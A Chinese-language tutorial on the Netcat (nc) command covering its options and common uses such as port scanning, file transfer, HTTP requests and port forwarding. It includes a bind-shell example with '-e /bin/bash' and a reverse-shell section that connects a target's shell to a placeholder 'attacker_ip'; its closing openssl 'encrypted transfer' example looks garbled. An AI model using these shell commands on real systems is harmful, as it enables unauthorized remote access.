# 一、Netcat 概述

> Netcat（常简写为 nc）是一个功能强大的网络工具，被称为"网络瑞士军刀"。它可以通过 TCP/UDP 协议进行读写操作，用于端口扫描、端口监听、文件传输、网络调试等多种用途。

# 二、基本语法格式

```bash
nc [options] [hostname] [port(s)]
```

# 三、主要参数详解

## 1. 连接模式参数

### `-v` / `--verbose`

- **功能**：详细输出模式
- **说明**：显示连接/监听过程的详细信息
- **示例**：

```bash
nc -v example.com 80
```

### `-vv`

- **功能**：更详细的输出
- **说明**：比 `-v` 显示更多调试信息

### `-z`

- **功能**：零 I/O 模式（端口扫描模式）
- **说明**：只测试端口连通性，不发送任何数据
- **示例**：

```bash
nc -zv example.com 20-80
```

### `-n`

- **功能**：禁用 DNS 解析
- **说明**：只使用 IP 地址，不解析主机名
- **示例**：

```bash
nc -n 192.168.1.1 80
```

### `-u`

- **功能**：使用 UDP 模式
- **说明**：默认使用 TCP，此选项切换为 UDP
- **示例**：

```bash
nc -u example.com 53
```

## 2. 监听模式参数

### `-l` / `--listen`

- **功能**：监听模式
- **说明**：作为服务器监听指定端口
- **示例**：

bash

```bash
nc -l 8080
```

### `-p` / `--source-port`

- **功能**：指定本地端口
- **说明**：在客户端模式指定源端口，在服务器模式指定监听端口
- **示例**：

```bash
# 监听端口
nc -l -p 9999
# 指定源端口连接
nc -p 5555 example.com 80
```

### `-k` / `--keep-open`

- **功能**：保持监听
- **说明**：在监听模式下，接受多个连接（默认只接受一个连接）
- **示例**：

```bash
nc -lk 9999
```

### `-s` / `--source`

- **功能**：指定源 IP 地址
- **说明**：绑定到本地特定 IP 地址
- **示例**：

```bash
nc -s 192.168.1.100 example.com 80
```

## 3. 数据传输参数

### `-e` / `--exec`

- **功能**：执行指定程序
- **说明**：连接建立后执行程序（常用于后门）
- **安全警告**：此功能可能被禁用
- **示例**：

```bash
nc -l -p 4444 -e /bin/bash
```

### `-c` / `--sh-exec`

- **功能**：通过 shell 执行命令
- **说明**：类似于 `-e`，但通过 shell 执行

### `-w` / `--wait`

- **功能**：设置超时时间（秒）
- **说明**：连接/读写的超时时间
- **示例**：

```bash
nc -w 5 example.com 80
```

### `-q`

- **功能**：EOF 后的等待时间
- **说明**：标准输入结束后等待指定秒数再关闭连接
- **示例**：

```bash
# 发送文件后等待2秒
echo "data" | nc -q 2 example.com 80
```

## 4. 输出控制参数

### `-o` / `--output`

- **功能**：十六进制转储输出文件
- **说明**：将传输的数据以十六进制格式保存到文件
- **示例**：

```bash
nc -o capture.txt example.com 80
```

### `-x` / `--hex-dump`

- **功能**：十六进制转储显示
- **说明**：在标准错误输出显示十六进制数据
- **示例**：

```bash
nc -x example.com 80
```

# 四、常用使用场景

## 1. 端口扫描

```bash
# 扫描单个端口
nc -zv example.com 80

# 扫描多个端口
nc -zv example.com 20-30

# 扫描UDP端口
nc -zvu example.com 53
```

## 2. 文件传输

```bash
# 接收端（服务器）
nc -l -p 9999 > received_file

# 发送端（客户端）
nc example.com 9999 < file_to_send
```

## 3. 端口监听/聊天服务器

```bash
# 服务器端
nc -l -p 8888

# 客户端连接
nc example.com 8888
```

## 4. HTTP 请求

```bash
# 手动发送HTTP请求
echo -e "GET / HTTP/1.1\r\nHost: example.com\r\n\r\n" | nc example.com 80

# 保存响应
echo -e "GET / HTTP/1.0\r\n\r\n" | nc example.com 80 > response.txt
```

## 5. 反向 Shell

```bash
# 攻击机监听
nc -lvp 4444

# 目标机连接（谨慎使用）
nc -e /bin/bash attacker_ip 4444
```

## 6. 端口转发/代理

```bash
# 简单的端口转发
nc -l -p 8080 -c "nc example.com 80"
```

## 7. 网络诊断

```bash
# 测试端口连通性
nc -z -w 3 example.com 22

# 发送测试数据
echo "TEST" | nc -w 2 example.com 80
```

## 8. UDP 测试

```bash
# UDP服务器
nc -lu 9999

# UDP客户端
nc -u example.com 9999
```

# 五、实用技巧组合

## 1. 持久监听 + 保持连接

```bash
nc -lkp 9999
```

## 2. 详细扫描 + 快速超时

```bash
nc -zv -w 1 example.com 1-1000
```

## 3. 文件传输带进度显示（结合 pv）

```bash
# 发送端
pv large_file | nc example.com 9999

# 接收端
nc -l -p 9999 | pv > received_file
```

## 4. 加密传输（结合 openssl）

```bash
# 服务器端
openssl s_server -accept 443 -cert server.pem | nc localhost 80

# 客户端
nc example.com 80 | openssl s_client -connect secure.com:443
```

